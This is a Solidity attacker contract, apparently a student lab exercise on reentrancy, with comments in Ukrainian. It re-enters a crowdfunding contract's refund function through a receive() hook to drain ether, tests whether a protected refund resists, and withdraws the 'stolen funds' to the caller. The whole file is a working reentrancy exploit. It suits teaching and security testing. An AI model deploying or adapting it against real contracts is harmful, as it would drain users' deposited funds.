// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

interface ICrowdfundingPlatformExploit {
    function contribute(uint256 campaignId) external payable;
    function vulnerableRefund(uint256 campaignId) external;
    function claimRefund(uint256 campaignId) external;
}

/**
 * @title Attacker
 * @author Салогуб А. С. (ПЗПІ-23-5)
 * @notice Контракт-атакувальник для практичного дослідження вразливості Reentrancy (Крок 4).
 */
contract Attacker {
    ICrowdfundingPlatformExploit public immutable victim;
    uint256 public targetCampaignId;
    bool public targetingSecure;

    constructor(address _victim) {
        victim = ICrowdfundingPlatformExploit(_victim);
    }

    /**
     * @notice Рекурсивна функція отримання коштів, що здійснює повторний вхід
     */
    receive() external payable {
        if (address(victim).balance >= 1 ether) {
            if (targetingSecure) {
                victim.claimRefund(targetCampaignId);
            } else {
                victim.vulnerableRefund(targetCampaignId);
            }
        }
    }

    /**
     * @notice Попередній внесок у кампанію до дедлайну
     */
    function setupDeposit(uint256 campaignId) external payable {
        targetCampaignId = campaignId;
        victim.contribute{value: msg.value}(campaignId);
    }

    /**
     * @notice Запуск атаки проти вразливої функції vulnerableRefund після дедлайну
     * @param campaignId Ідентифікатор простроченої неуспішної кампанії
     */
    function attackVulnerable(uint256 campaignId) external {
        targetCampaignId = campaignId;
        targetingSecure = false;
        victim.vulnerableRefund(campaignId);
    }

    /**
     * @notice Спроба запуску атаки проти захищеної функції claimRefund після дедлайну
     * @param campaignId Ідентифікатор простроченої неуспішної кампанії
     */
    function attackSecure(uint256 campaignId) external {
        targetCampaignId = campaignId;
        targetingSecure = true;
        victim.claimRefund(campaignId);
    }

    /**
     * @notice Виведення викрадених коштів на адресу власника
     */
    function withdrawStolenFunds() external {
        (bool success, ) = msg.sender.call{value: address(this).balance}("");
        require(success, "Withdraw failed");
    }
}
